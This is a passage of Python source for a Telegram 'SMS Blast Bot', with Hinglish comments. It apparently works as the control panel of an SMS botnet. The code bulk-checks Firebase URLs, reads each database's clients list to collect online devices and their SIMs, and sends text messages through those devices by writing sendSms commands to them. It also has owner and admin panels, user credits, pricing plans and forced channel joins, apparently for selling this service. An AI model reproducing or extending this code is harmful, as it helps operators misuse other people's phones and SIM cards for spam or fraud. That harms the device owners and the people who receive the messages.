    total_parallel = max_parallel or _ADD_MAX_PARALLEL
    per_lane_par = max(3, total_parallel // n_lanes)

    # NOTE: bulk_add_begin() public wrapper (smart_add_firebases) mein already
    # call ho chuka hai — yahan dobara call nahi karna.
    result_lock = asyncio.Lock()
    prog = {
        "done": 0, "added": 0, "failed": 0,
        "lane_done": [0] * n_lanes,
        "lane_total": [len(j) for j in lane_jobs],
        "lanes": n_lanes,
    }

    id_seq = [0]

    def _make_entry(label, url, check):
        # NOTE (FIX): 50 parallel adds mein time+random se ID collide ho sakti
        # thi (ek hi millisecond + same random). Ab monotonic counter bhi jud
        # gaya hai — 500+ URLs add karne par bhi ID 100% unique rahegi.
        id_seq[0] += 1
        fb_id = str(int(time.time() * 1000) * 1000 + id_seq[0])
        entry = {
            "id": fb_id, "url": url.rstrip("/"),
            "label": (label or url.replace("https://", "").split(".")[0])[:30],
            "added_at": int(time.time()), "total": check.get("total", 0),
            "online": check.get("online", 0),
            "db_overview": check.get("db_overview", {}) or {},
            "check_history": check.get("history", []),
            "passed_on": check.get("passed_on"),
        }
        if mode == "200":
            entry["add_mode"] = "200_ok"
            entry["status_code"] = check.get("status", 0)
        return entry

    def _passed(check) -> bool:
        if mode == "200":
            return bool(check.get("ok"))
        return (check.get("passed_on") is not None
                and check.get("total", 0) > 0
                and check.get("online", 0) > 0)

    async def _check_one(url):
        try:
            if mode == "200":
                return await asyncio.wait_for(fb_check_200_with_retry(url, max_retries=2),
                                              timeout=_ADD_URL_TIMEOUT)
            return await asyncio.wait_for(fb_check_with_retry(url, max_retries=2),
                                          timeout=_ADD_URL_TIMEOUT)
        except asyncio.TimeoutError:
            log.warning(f"smart_add timeout: {url}")
            return {"url": url, "status": 0, "valid": False, "ok": False, "total": 0,
                    "online": 0, "db_overview": {}, "history": [], "passed_on": None}
        except Exception as e:
            log.warning(f"smart_add check error {url}: {e}")
            return {"url": url, "status": 0, "valid": False, "ok": False, "total": 0,
                    "online": 0, "db_overview": {}, "history": [], "passed_on": None}

    def _renew_lease():
        # NOTE: har URL ke baad scanner-pause lease renew — bahut lambi job
        # (30+ min) mein bhi background scanner beech mein nahi chalega.
        global BULK_ADD_LEASE_UNTIL
        BULK_ADD_LEASE_UNTIL = time.time() + 1800.0

    async def _report(last_url, stage, done=None, ttl=None, add=None, fail=None):
        _renew_lease()
        if not progress_cb:
            return
        snapshot = {
            "lane_done": list(prog["lane_done"]),
            "lane_total": list(prog["lane_total"]),
            "lanes": prog["lanes"], "mode": mode,
            "retry_done": prog.get("retry_done", 0),
            "retry_total": prog.get("retry_total", 0),
        }
        try:
            await progress_cb(
                prog["done"] if done is None else done,
                total if ttl is None else ttl,
                prog["added"] if add is None else add,
                prog["failed"] if fail is None else fail,
                last_url, stage=stage, lanes_info=snapshot
            )
        except TypeError:
            # purana signature (lanes_info nahi leta) — degrade gracefully
            try:
                await progress_cb(
                    prog["done"] if done is None else done,
                    total if ttl is None else ttl,
                    prog["added"] if add is None else add,
                    prog["failed"] if fail is None else fail,
                    last_url, stage=stage
                )
            except Exception as e:
                log.warning(f"smart_add progress_cb error: {e}")
        except Exception as e:
            log.warning(f"smart_add progress_cb error: {e}")

    async def _worker(li: int, item):
        label, url = item
        check = await _check_one(url)
        ok = _passed(check)
        async with result_lock:
            prog["done"] += 1
            prog["lane_done"][li] += 1
            if ok:
                entry = _make_entry(label, url, check)
                d.setdefault("firebases", []).append(entry)
                added.append(entry)
                prog["added"] += 1
            else:
                failed.append({"url": url, "label": label,
                               "reason": "status_not_200" if mode == "200" else "no_online_or_invalid",
                               "status": check.get("status", 0), "total": check.get("total", 0),
                               "online": check.get("online", 0), "history": check.get("history", [])})
                prog["failed"] += 1
        # NOTE: report hamesha lock ke BAAHAR — pehle Telegram edit lock ke
        # andar hota tha, jisse saare workers ek dusre ka intezaar karte the.
        await _report(url, "main")

    async def _run_lane(li: int, jobs: list):
        if not jobs:
            return
        sem = asyncio.Semaphore(per_lane_par)

        async def _guarded(it):
            async with sem:
                await _worker(li, it)

        await asyncio.gather(*(_guarded(it) for it in jobs))

    log.info(f"smart_add [{mode}] {total} URLs -> {n_lanes} lanes "
             f"({per_lane_par} parallel/lane, timeout {_ADD_URL_TIMEOUT}s)")

    await asyncio.gather(*(_run_lane(i, lane_jobs[i]) for i in range(n_lanes)))

    # Main pass 100% par force karo (bar kabhi 99% par nahi rukega)
    await _report(to_check[-1][1], "main", done=total, ttl=total)


    # ---------- EXTRA RETRY ROUND -----------------------------------------
    # "online" mode: har failed URL ko ek aakhri mauka.
    # "200" mode  : sirf unhe dobara try karo jinki request hi fail hui thi
    #               (status 0 / 5xx / timeout) — 401/403/404 dobara nahi.
    recovered = 0
    retry_batch = []
    not_retryable = []
    for it in failed:
        if mode == "200":
            if it.get("status") in (0, 429, 500, 502, 503, 504):
                retry_batch.append(it)
            else:
                not_retryable.append(it)
        else:
            retry_batch.append(it)
    if retry_batch:
        real_failed = list(not_retryable)
        retry_total = len(retry_batch)
        retry_done = 0
        retry_sem = asyncio.Semaphore(max(4, total_parallel // 2))
        prog["retry_total"] = retry_total
        prog["retry_done"] = 0

        async def retry_process(item):
            nonlocal retry_done, recovered
            async with retry_sem:
                check = await _check_one(item["url"])
            ok = _passed(check)
            async with result_lock:
                retry_done += 1
                prog["retry_done"] = retry_done
                if ok:
                    entry = _make_entry(item.get("label"), item["url"], check)
                    d.setdefault("firebases", []).append(entry)
                    added.append(entry)
                    recovered += 1
                else:
                    real_failed.append(item)
            # NOTE (FIX): main bar 100% hi rehta hai; retry apni alag line
            # mein dikhta hai — isliye "99% se 0% pe jump" nahi hota.
            await _report(item["url"], "retry", done=total, ttl=total,
                          add=len(added), fail=len(real_failed))

        await asyncio.gather(*(retry_process(it) for it in retry_batch))
        failed = real_failed

    if added:
        save(d)
        for entry in added:
            log_activity(d, "firebase_added", uid,
                         f"{entry['url']} (online={entry['online']}/{entry['total']}"
                         f"{', 200-ok mode' if mode == '200' else ''})")
        save(d)

    return {"added": added, "skipped": skipped, "failed": failed,
            "total_found": len(candidates), "recovered": recovered, "mode": mode}

def make_live_progress_editor(message: Message, title: str = "Scanning URLs", mode: str = "online"):
    """Returns a progress_cb that live-edits ONE message (no spam of new
    messages) as URLs finish checking in parallel lanes — throttled so
    Telegram's edit rate-limit doesn't get hit.

    NOTE (FIX): (1) kabhi bhi 100% se kam par "stuck" nahi dikhega — main
    pass ke aakhir mein done==total force hota hai; (2) lane-wise progress bhi
    usi ek message mein dikhta hai (5 lanes = 5 mini bars), isliye kaam
    background mein divide hua hua clearly dikhta hai.
    """
    state = {"last_edit": 0.0, "last_text": ""}
    # NOTE (FIX): 50 parallel workers ek hi message ko edit kar rahe the —
    # Telegram "message is not modified" / flood errors deta tha aur updates
    # drop ho jaate the (isi wajah se progress 99% pe ruka lagta tha). Ab ek
    # asyncio lock se edits serialized hain.
    edit_lock = asyncio.Lock()

    def _mini_bar(done: int, total: int) -> str:
        if total <= 0:
            return "·"
        p = int(done * 4 / total)
        return "▰" * p + "▱" * (4 - p)

    async def _cb(done: int, total: int, added_n: int, failed_n: int,
                  last_url: str = "", stage: str = "main", lanes_info: dict = None):
        now = time.time()
        is_final = total > 0 and done >= total and stage == "main"
        # Main pass ka 100% wala final edit hamesha jaata hai; retry stage
        # normal throttle ke andar rehta hai (warna flood-limit lag jaati hai).
        if not is_final and (now - state["last_edit"]) < 1.2:
            return
        # Normal updates: agar koi edit already chal raha hai to chhod do
        # (throttle se agli update aa jaayegi). FINAL 100% update ke liye
        # lock ka intezaar karte hain — warna wahi 100% miss ho jaata tha.
        if edit_lock.locked() and not is_final:
            return
        state["last_edit"] = now

        pct = int((done / total) * 100) if total else 100
        if done >= total:
            pct = 100
        bar_len = 14
        filled = int(bar_len * pct / 100)
        bar = "▓" * filled + "░" * (bar_len - filled)
        short_url = (last_url[:40] + "…") if len(last_url) > 40 else last_url

        if stage == "retry":
            stage_label = "RETRYING FAILED"
        elif mode == "200":
            stage_label = "200 OK MODE — LIVE"
        else:
            stage_label = "LIVE"

        text = (
            f"{em(EMOJI_ROCKET, '⚡')} <b>{sc(title)} — {stage_label}</b>\n\n"
            f"Total: url {total}\n"
            f"<code>{bar}</code> <b>{pct}%</b>\n"
            f"{em(EMOJI_STAR, '📊')} Checked: <b>{done}/{total}</b> (parallel lanes)\n"
            f"{em(EMOJI_CHECK, '✅')} Added: <b>{added_n}</b>\n"
            f"{em(EMOJI_CROSS, '❌')} Failed: <b>{failed_n}</b>\n"
        )

        if lanes_info and lanes_info.get("lanes", 0) > 1:
            lane_done = lanes_info.get("lane_done") or []
            lane_total = lanes_info.get("lane_total") or []
            lane_lines = []
            for i in range(min(len(lane_done), len(lane_total), 8)):
                lane_lines.append(
                    f"L{i+1} <code>{_mini_bar(lane_done[i], lane_total[i])}</code> "
                    f"{lane_done[i]}/{lane_total[i]}"
                )
            if lane_lines:
                text += "\n🧵 <b>Lanes (background):</b>\n" + "  •  ".join(lane_lines) + "\n"

        if lanes_info and lanes_info.get("retry_total"):
            rd = lanes_info.get("retry_done", 0)
            rt = lanes_info["retry_total"]
            rpct = int((rd / rt) * 100) if rt else 100
            text += (f"\n{em(EMOJI_WARNING, '🔁')} <b>Retry round:</b> "
                     f"<b>{rd}/{rt}</b> ({rpct}%)\n")

        if short_url and not is_final:
            text += f"{em(EMOJI_FIRE, '🔎')} Last: <code>{esc(short_url)}</code>\n"
        if stage == "retry":
            text += f"\n{em(EMOJI_WARNING, '🔁')} <i>Retrying failed ones — main scan 100% done.</i>"
        elif is_final:
            text += f"\n{em(EMOJI_CHECK, '🏁')} <i>Done! Preparing report...</i>"

        if text == state["last_text"]:
            return
        state["last_text"] = text
        async with edit_lock:
            try:
                await message.edit_text(text, parse_mode="HTML")
            except TelegramBadRequest:
                pass
            except Exception as e:
                log.warning(f"live progress edit failed: {e}")

    return _cb

def format_smart_add_report(result: dict) -> str:
    checked_n = len(result["added"]) + len(result["failed"])
    is_200 = result.get("mode") == "200"
    lines = [
        f"<b>{banner()}</b>\n",
        f"{em(EMOJI_FIRE, '🔥')} <b>Smart Add Report"
        f"{' (200 OK MODE)' if is_200 else ''}</b>\n",
        f"{em(EMOJI_STAR, '🔍')} Total URLs found: <b>{result['total_found']}</b>\n",
        f"{em(EMOJI_ROCKET, '⚡')} Checked (parallel lanes): <b>{checked_n}</b> | Duplicate-skipped: <b>{len(result['skipped'])}</b>\n"
    ]
    if is_200:
        lines.append(f"{em(EMOJI_CHECK, '🟢')} Rule: HTTP <b>200</b> = added "
                     f"<i>(device 0 / all offline bhi add)</i>\n")
    if result.get("recovered"):
        lines.append(f"{em(EMOJI_CHECK, '🔁')} Recovered on retry: <b>{result['recovered']}</b>\n")
    if result["added"]:
        lines.append(f"\n{em(EMOJI_CHECK, '✅')} <b>Added ({len(result['added'])})</b>")
        for a in result["added"][:15]:
            if is_200:
                lines.append(f"• <code>{a['url']}</code>\n"
                             f"  📦 Total: {a.get('total', 0)} | 🟢 Online: {a.get('online', 0)} | "
                             f"🔖 Status: {a.get('status_code', 200)}")
            else:
                lines.append(f"• <code>{a['url']}</code>\n  📦 Total: {a['total']} | 🟢 Online: {a['online']} | ✅ Passed attempt: {a['passed_on']}/3")
    if result["skipped"]:
        lines.append(f"\n{em(EMOJI_WARNING, '⚠️')} <b>Skipped ({len(result['skipped'])})</b>")
        for s in result["skipped"][:10]:
            lines.append(f"• <code>{s['url']}</code> — duplicate")
    if result["failed"]:
        lines.append(f"\n{em(EMOJI_CROSS, '❌')} <b>Failed after retry ({len(result['failed'])})</b>")
        for f in result["failed"][:10]:
            hist = " → ".join(f"#{h['attempt']}:[{h['status']}/{h['total']}/{h['online']}]" for h in f.get("history", []))
            lines.append(f"• <code>{f['url']}</code>" + (f"\n  {hist}" if hist else f"\n  status: {f.get('status', 0)}"))
    return _trim_report(lines)


async def safe_bulk_add(wait_msg, text: str, d: dict, uid: int, progress_cb, mode: str = "online"):
    """smart_add_firebases ko try/except mein chalata hai. Agar andar koi
    unexpected error aaye to bhi live progress message 'Scanning...' par
    atka nahi rehta — saaf error message milta hai aur state clear hota hai."""
    try:
        return await smart_add_firebases(text, d, uid, progress_cb=progress_cb, mode=mode)
    except Exception as e:
        log.exception(f"bulk add failed ({mode}): {e}")
        try:
            await wait_msg.edit_text(
                f"{em(EMOJI_CROSS, '❌')} <b>Bulk add fail ho gaya</b>\n\n"
                f"<code>{esc(str(e)[:200])}</code>\n\n"
                f"<i>Jo URLs add ho chuki hain wo save hain. Dobara try karein.</i>",
                reply_markup=fb_menu_kb(load()), parse_mode="HTML")
        except Exception:
            pass
        return None

_REPORT_CHAR_LIMIT = 3600   # Telegram hard limit 4096 — margin chhod kar

def _trim_report(lines: list) -> str:
    """Report ko Telegram ke message limit ke andar rakhta hai. Bahut zyada
    entries hon to list ko kaat kar '... aur N more' likh deta hai (isse
    edit_text kabhi 'message is too long' se fail nahi hota)."""
    out, used = [], 0
    for i, ln in enumerate(lines):
        if used + len(ln) + 1 > _REPORT_CHAR_LIMIT:
            remaining = len(lines) - i
            out.append(f"\n<i>… aur {remaining} line(s) — export button se poora "
                       f"data .txt mein dekhein.</i>")
            break
        out.append(ln)
        used += len(ln) + 1
    return "\n".join(out)

async def get_all_online_devices(d: dict, progress_cb=None) -> list:
    """progress_cb(done_firebases, total_firebases) is called as each firebase
    finishes scanning (not per-device, to avoid spamming edits) — lets callers
    show a LIVE 'scanning X/Y...' message instead of a silent 1-minute wait."""
    fbs = d.get("firebases", [])
    if not fbs:
        return []
    results = []
    current_fb_ids = {fb["id"] for fb in fbs}
    global CACHED_DEVICES
    CACHED_DEVICES = [dev for dev in CACHED_DEVICES if dev.get("fb_id") in current_fb_ids]

    # NOTE (MAJOR SPEED-UP / SCALE FIX): the old code did ONE HTTP request
    # PER DEVICE ("/clients/{id}.json") — at 1-2 lakh devices that is
    # 100,000-200,000 individual network calls EVERY scan cycle, which is why
    # scans crawled and risked crashing the host. Now each firebase is
    # fetched in exactly ONE request ("/clients.json", full — not shallow),
    # and online/offline/total are computed from that single response in
    # memory, with zero further network calls. A firebase-level semaphore
    # (not a per-device one) caps how many firebases are fetched at once, so
    # thousands of firebases scan in parallel batches instead of one device
    # at a time.
    _fb_sem = asyncio.Semaphore(40)
    _done_count = 0
    _progress_lock = asyncio.Lock()
    _cum_online = 0
    _cum_total = 0

    async def fetch_one(fb: dict):
        nonlocal _cum_online, _cum_total
        fb_total = 0
        fb_online = 0
        full_url = fb["url"].rstrip("/") + "/clients.json"
        try:
            async with _fb_sem:
                # NOTE (SPEED FIX): shared keep-alive session — pehle har
                # firebase ke liye naya ClientSession banta tha (TLS handshake
                # + socket waste), jo poore scan ko bahut slow kar deta tha.
                s = await get_http_session()
                async with s.get(full_url, timeout=aiohttp.ClientTimeout(total=20)) as r:
                    if r.status != 200:
                        all_devices = {}
                    else:
                        txt = (await r.text()).strip()
                        all_devices = json.loads(txt) if (txt and txt != "null") else {}
                        if not isinstance(all_devices, dict):
                            all_devices = {}

            fb_total = len(all_devices)
            for dev_id, dev_data in all_devices.items():
                if not isinstance(dev_data, dict):
                    continue
                if device_is_online(dev_data):
                    fb_online += 1
                    name = dev_data.get("deviceName") or dev_data.get("name") or dev_id[:16]
                    sims = dev_data.get("sims", [])
                    results.append({
                        "fb_id": fb["id"],
                        "fb_url": fb["url"],
                        "fb_label": fb.get("label", fb["url"][:30]),
                        "dev_id": dev_id,
                        "dev_name": name,
                        "sims": sims,
                    })
        except Exception as e:
            log.warning(f"fb_full_get {fb['url']}: {e}")

        # Keep FB_DEVICE_COUNTS as the single source of truth for "per
        # firebase" stats, updated by BOTH the manual Refresh button and the
        # automatic background scanner — fixes the old "😴 NO DATA" bug where
        # a manual refresh never touched this dict at all.
        global FB_DEVICE_COUNTS
        FB_DEVICE_COUNTS[fb["id"]] = {
            "label": fb.get("label", fb["url"][:30]),
            "online": fb_online,
            "total": fb_total,
            "last_update": int(time.time())
        }

        nonlocal _done_count
        async with _progress_lock:
            _done_count += 1
            n = _done_count
            _cum_online += fb_online
            _cum_total += fb_total
            cum_online, cum_total = _cum_online, _cum_total
        if progress_cb:
            try:
                await progress_cb(n, len(fbs), fb.get("label", fb["url"][:30]),
                                   fb_total, fb_online, cum_online, cum_total)
            except Exception as e:
                log.warning(f"scan progress_cb error: {e}")

    await asyncio.gather(*(fetch_one(fb) for fb in fbs))
    return results

def make_scan_progress_editor(message: Message, title: str = "Scanning Devices"):
    """LIVE 'scanning X/Y firebases...' message that updates as each firebase
    finishes — shows the current firebase, its own device total/online/offline,
    AND a running total across everything scanned so far. Caller is
    responsible for deleting/replacing this message once the scan finishes."""
    state = {"last_edit": 0.0}

    async def _cb(done: int, total: int, current_label: str = "", fb_total: int = 0,
                  fb_online: int = 0, cum_online: int = 0, cum_total: int = 0):
        now = time.time()
        is_final = done >= total
        if not is_final and (now - state["last_edit"]) < 1.0:
            return
        state["last_edit"] = now
        pct = int((done / total) * 100) if total else 100
        bar_len = 14
        filled = int(bar_len * pct / 100)
        bar = "▓" * filled + "░" * (bar_len - filled)
        fb_offline = max(0, fb_total - fb_online)
        cum_offline = max(0, cum_total - cum_online)
        text = (
            f"{em(EMOJI_FIRE, '🔥')} <b>{sc(title)} — LIVE</b>\n\n"
            f"<code>{bar}</code> <b>{pct}%</b>\n"
            f"{em(EMOJI_FIRE, '🔥')} Firebases scanned: <b>{done}/{total}</b>\n"
            f"Current Firebase {em(EMOJI_FIRE, '🔥')}:- {esc(current_label[:30])}\n"
            f"Device total 📱 <b>{fb_total}</b> , / Online Device {em(EMOJI_CHECK, '✅')}:- <b>{fb_online}</b> / offline {em(EMOJI_CROSS, '❌')} - <b>{fb_offline}</b>\n\n"
            f"{em(EMOJI_STAR, '📊')} <u>Running total so far</u>\n"
            f"📱 Total: <b>{cum_total}</b> | ✅ Online: <b>{cum_online}</b> | ❌ Offline: <b>{cum_offline}</b>"
        )
        if is_final:
            text += f"\n\n{em(EMOJI_CHECK, '🏁')} <i>Done!</i>"
        try:
            await message.edit_text(text, parse_mode="HTML")
        except TelegramBadRequest:
            pass
        except Exception as e:
            log.warning(f"scan progress edit failed: {e}")

    return _cb

async def send_sms_via_device(fb_url: str, dev_id: str, sim_slot: int, to: str, message: str) -> bool:
    return await fb_put(
        fb_url,
        f"/clients/{dev_id}/webhookEvent/sendSms.json",
        {
            "from": sim_slot,
            "to": to.strip(),
            "message": message.strip(),
            "isSended": False,
            "timestamp": int(time.time())
        }
    )

async def check_membership(bot: Bot, uid: int, channel_id: str) -> bool:
    try:
        chat_id = int(str(channel_id).strip())
        member = await bot.get_chat_member(chat_id, uid)
        return member.status in ("member", "administrator", "creator")
    except Exception as e:
        log.error(f"Force Join check failed for channel {channel_id}: {e}")
        return False

async def user_joined_all(bot: Bot, uid: int, d: dict) -> tuple[bool, list]:
    if is_owner(uid, d):
        return True, []

    fj = d.get("force_join", {})
    if not fj.get("enabled", False):
        return True, []

    channels = fj.get("channels", [])
    missing = []
    for ch in channels:
        if ch.get("required", True):
            if not await check_membership(bot, uid, ch["id"]):
                missing.append(ch)
    return len(missing) == 0, missing

def force_join_text(missing: list, d: dict = None) -> str:
    if d and d.get("force_join", {}).get("text"):
        return d["force_join"]["text"]
    lines = [
        f"{em(EMOJI_CROSS, '⛔')} <b>{sc('bot use karne ke liye pehle join karein!')}</b>\n\n",
        f"{em(EMOJI_BELL, '👇')} ɴɪᴄʜᴇ ᴅɪʏᴇ ɢᴀʏᴇ ᴄʜᴀɴɴᴇʟs/ɢʀᴏᴜᴘs ᴊᴏɪɴ ᴋᴀʀᴇɪɴ:"
    ]
    for ch in missing:
        lines.append(f"\n• <a href='{ch['link']}'>{ch.get('title', 'Channel')}</a>")
    lines.append(f"\n\n<i>{sc('join karne ke baad /start karein ya refresh dabayein.')}</i>")
    return "\n".join(lines)

def force_join_kb(missing: list) -> InlineKeyboardMarkup:
    rows = []
    for ch in missing:
        rows.append([btn_url(f"ᴊᴏɪɴ {ch.get('title', 'Channel')}", ch["link"], EMOJI_BELL, "🔔")])
    rows.append([btn("ʀᴇғʀᴇsʜ / ᴄʜᴇᴄᴋ", "fj:check", EMOJI_GEAR, "🔄")])
    return InlineKeyboardMarkup(inline_keyboard=rows)

async def send_force_join(bot: Bot, chat_id: int, missing: list, d: dict, message_to_edit: Message = None):
    """Send (or edit, if no media) the force-join prompt — media-aware, custom-text-aware."""
    fj = d.get("force_join", {})
    text = force_join_text(missing, d)
    markup = force_join_kb(missing)
    media = fj.get("media")
    media_type = fj.get("media_type")
    if media:
        try:
            if media_type == "video":
                await bot.send_video(chat_id, media, caption=text, reply_markup=markup, parse_mode="HTML")
            elif media_type == "animation":
                await bot.send_animation(chat_id, media, caption=text, reply_markup=markup, parse_mode="HTML")
            else:
                await bot.send_photo(chat_id, media, caption=text, reply_markup=markup, parse_mode="HTML")
            return
        except Exception as e:
            log.warning(f"Force join media send failed, falling back to text: {e}")
    if message_to_edit is not None:
        try:
            await message_to_edit.edit_text(text, reply_markup=markup, parse_mode="HTML", disable_web_page_preview=True)
            return
        except TelegramBadRequest:
            pass
    await bot.send_message(chat_id, text, reply_markup=markup, parse_mode="HTML", disable_web_page_preview=True)

def fmt_time(ts: int) -> str:
    return datetime.fromtimestamp(ts).strftime("%d/%m/%Y %H:%M")

def fmt_duration(seconds: int) -> str:
    if seconds < 60:
        return f"{seconds}s"
    return f"{seconds // 60}m {seconds % 60}s"

def owner_panel_text(d: dict) -> str:
    fbs = d.get("firebases", [])
    owners = d.get("owners", [])
    admins = d.get("admins", [])
    users = d.get("users", {})
    stats = d.get("stats", {})
    videos = d.get("videos", [])
    mode = f"{em(EMOJI_CHECK, '🟢')} ғʀᴇᴇ" if d.get("free_mode") else f"{em(EMOJI_CROSS, '🔴')} ᴀᴘᴘʀᴏᴠᴀʟ ʀᴇǫᴜɪʀᴇᴅ"
    fj = d.get("force_join", {})
    fj_status = f"{em(EMOJI_CHECK, '🟢')} ᴏɴ" if fj.get("enabled") else f"{em(EMOJI_CROSS, '🔴')} ᴏғғ"
    active_sessions = len([s for s in USER_SESSIONS.values() if s.task and not s.task.done()])
    scan_info = get_scan_status()

    # NOTE (FIXED): with many firebases (100+), listing every single one made
    # this message exceed Telegram's 4096-char limit -> "message is too long"
    # -> the WHOLE /start reply silently failed to send (only the earlier
    # fire-emoji flash got through). Now capped to the busiest 20, with a
    # "+N more" note, so the panel always sends successfully.
    fb_lines = []
    _fb_items_sorted = sorted(FB_DEVICE_COUNTS.items(), key=lambda kv: -kv[1].get("online", 0))
    _FB_LIST_CAP = 10
    for fb_id, fb_data in _fb_items_sorted[:_FB_LIST_CAP]:
        age = int(time.time() - fb_data.get("last_update", 0))
        status = em(EMOJI_CHECK, "🟢") if age < 60 else em(EMOJI_WARNING, "🟡") if age < 300 else em(EMOJI_CROSS, "🔴")
        fb_lines.append(f"  {status} {fb_data['label'][:20]}: {fb_data['online']} ᴏɴʟɪɴᴇ")
    if len(_fb_items_sorted) > _FB_LIST_CAP:
        fb_lines.append(f"  ...+{len(_fb_items_sorted) - _FB_LIST_CAP} more (use Firebase menu to see all)")
    fb_summary = "\n".join(fb_lines) if fb_lines else f"  {em(EMOJI_WARNING, '😴')} ɴᴏ ᴅᴀᴛᴀ"

    protected_count = len(PROTECTED_NUMBERS)

    return (
        f"<b>{banner()}</b>\n\n"
        f"<b>{styled('Owner Panel', '👑')}</b>\n"
        f"sᴍs ʙʟᴀsᴛ ʙᴏᴛ {_VERSION}\n"
        f"<b>Owner:</b> {SUPER_ADMIN_NAME}\n\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"{em(EMOJI_FIRE, '🔥')} ғɪʀᴇʙᴀsᴇ ᴅʙs  : <b>{len(fbs)}</b>\n"
        f"{em(EMOJI_CROWN, '👑')} sᴜᴘᴇʀ ᴀᴅᴍɪɴs  : <b>{len(owners)}</b>/6\n"
        f"{em(EMOJI_SHIELD, '🛡')} ᴀᴅᴍɪɴs        : <b>{len(admins)}</b>\n"
        f"{em(EMOJI_STAR, '👥')} ᴛᴏᴛᴀʟ ᴜsᴇʀs   : <b>{len(users)}</b>\n"
        f"{em(EMOJI_VIDEO, '📹')} ᴠɪᴅᴇᴏs        : <b>{len(videos)}</b>\n"
        f"{em(EMOJI_CHECK, '📤')} ᴛᴏᴛᴀʟ sᴇɴᴛ    : <b>{stats.get('total_sent', 0)}</b>\n"
        f"{em(EMOJI_CROSS, '❌')} ᴛᴏᴛᴀʟ ғᴀɪʟᴇᴅ  : <b>{stats.get('total_failed', 0)}</b>\n"
        f"{em(EMOJI_ROCKET, '🚀')} ᴀᴄᴛɪᴠᴇ sᴇɴᴅs  : <b>{active_sessions}</b>\n"
        f"{em(EMOJI_GIFT, '🔓')} ᴀᴄᴄᴇss ᴍᴏᴅᴇ   : {mode}\n"
        f"{em(EMOJI_BELL, '📢')} ғᴏʀᴄᴇ ᴊᴏɪɴ    : {fj_status}\n"
        f"{em(EMOJI_MONEY, '💳')} ᴘʀɪᴄɪɴɢ ᴘʟᴀɴs : <b>{len(d.get('pricing', {}).get('plans', []))}</b>\n"
        f"{em(EMOJI_LOCK, '🔒')} ᴘʀᴏᴛᴇᴄᴛᴇᴅ     : <b>{protected_count}</b>\n"
        f"{em(EMOJI_PHONE, '📱')} ᴘᴇʀ ғɪʀᴇʙᴀsᴇ  :\n{fb_summary}\n"
        f"{em(EMOJI_GEAR, '🔄')} sᴄᴀɴɴᴇʀ       : {scan_info}\n"
        f"━━━━━━━━━━━━━━━━━━"
        f"{dev_credit_line()}"
    )

def admin_panel_text(d: dict) -> str:
    users = d.get("users", {})
    stats = d.get("stats", {})
    banned = d.get("banned", [])
    videos = d.get("videos", [])
    mode = f"{em(EMOJI_CHECK, '🟢')} ғʀᴇᴇ" if d.get("free_mode") else f"{em(EMOJI_CROSS, '🔴')} ᴀᴘᴘʀᴏᴠᴀʟ ʀᴇǫᴜɪʀᴇᴅ"
    active_sessions = len([s for s in USER_SESSIONS.values() if s.task and not s.task.done()])
    scan_info = get_scan_status()

    # NOTE (FIXED): with many firebases (100+), listing every single one made
    # this message exceed Telegram's 4096-char limit -> "message is too long"
    # -> the WHOLE /start reply silently failed to send (only the earlier
    # fire-emoji flash got through). Now capped to the busiest 20, with a
    # "+N more" note, so the panel always sends successfully.
    fb_lines = []
    _fb_items_sorted = sorted(FB_DEVICE_COUNTS.items(), key=lambda kv: -kv[1].get("online", 0))
    _FB_LIST_CAP = 10
    for fb_id, fb_data in _fb_items_sorted[:_FB_LIST_CAP]:
        age = int(time.time() - fb_data.get("last_update", 0))
        status = em(EMOJI_CHECK, "🟢") if age < 60 else em(EMOJI_WARNING, "🟡") if age < 300 else em(EMOJI_CROSS, "🔴")
        fb_lines.append(f"  {status} {fb_data['label'][:20]}: {fb_data['online']} ᴏɴʟɪɴᴇ")
    if len(_fb_items_sorted) > _FB_LIST_CAP:
        fb_lines.append(f"  ...+{len(_fb_items_sorted) - _FB_LIST_CAP} more (use Firebase menu to see all)")
    fb_summary = "\n".join(fb_lines) if fb_lines else f"  {em(EMOJI_WARNING, '😴')} ɴᴏ ᴅᴀᴛᴀ"

    protected_count = len(PROTECTED_NUMBERS)

    return (
        f"<b>{styled('Admin Panel', '🛡')}</b>\n"
        f"sᴍs ʙʟᴀsᴛ ʙᴏᴛ {_VERSION}\n\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"{em(EMOJI_STAR, '👥')} ᴛᴏᴛᴀʟ ᴜsᴇʀs   : <b>{len(users)}</b>\n"
        f"{em(EMOJI_VIDEO, '📹')} ᴠɪᴅᴇᴏs        : <b>{len(videos)}</b>\n"
        f"{em(EMOJI_CROSS, '🚫')} ʙᴀɴɴᴇᴅ        : <b>{len(banned)}</b>\n"
        f"{em(EMOJI_CHECK, '📤')} ᴛᴏᴛᴀʟ sᴇɴᴛ    : <b>{stats.get('total_sent', 0)}</b>\n"
        f"{em(EMOJI_CROSS, '❌')} ᴛᴏᴛᴀʟ ғᴀɪʟᴇᴅ  : <b>{stats.get('total_failed', 0)}</b>\n"
        f"{em(EMOJI_ROCKET, '🚀')} ᴀᴄᴛɪᴠᴇ sᴇɴᴅs  : <b>{active_sessions}</b>\n"
        f"{em(EMOJI_FIRE, '🔥')} ғɪʀᴇʙᴀsᴇ ᴅʙs  : <b>{len(d.get('firebases', []))}</b>\n"
        f"{em(EMOJI_LOCK, '🔒')} ᴘʀᴏᴛᴇᴄᴛᴇᴅ     : <b>{protected_count}</b>\n"
        f"{em(EMOJI_PHONE, '📱')} ᴘᴇʀ ғɪʀᴇʙᴀsᴇ  :\n{fb_summary}\n"
        f"{em(EMOJI_GIFT, '🔓')} ᴀᴄᴄᴇss ᴍᴏᴅᴇ   : {mode}\n"
        f"{em(EMOJI_GEAR, '🔄')} sᴄᴀɴɴᴇʀ       : {scan_info}\n"
        f"━━━━━━━━━━━━━━━━━━"
        f"{dev_credit_line()}"
    )

def user_home_text(uid: int, d: dict) -> str:
    udata = d["users"].get(str(uid), {})
    fbs = d.get("firebases", [])
    credits = udata.get("credits", 0)
    scan_info = get_scan_status()
    return (
        f"<b>{banner()}</b>\n\n"
        f"{em(EMOJI_PHONE, '📱')} <b>{font_fullwidth(f'SMS Blast Bot {_VERSION}')}</b>\n"
        f"<b>Owner:</b> {SUPER_ADMIN_NAME}\n\n"
        f"{em(EMOJI_STAR, '👤')} ʀᴏʟᴇ    : {role_tag(uid, d)}\n"
        f"{em(EMOJI_MONEY, '💰')} ᴄʀᴇᴅɪᴛs : <b>{credits}</b>\n"
        f"{em(EMOJI_STAR, '🔢')} ᴜsᴇs    : <b>{udata.get('uses', 0)}</b>\n"
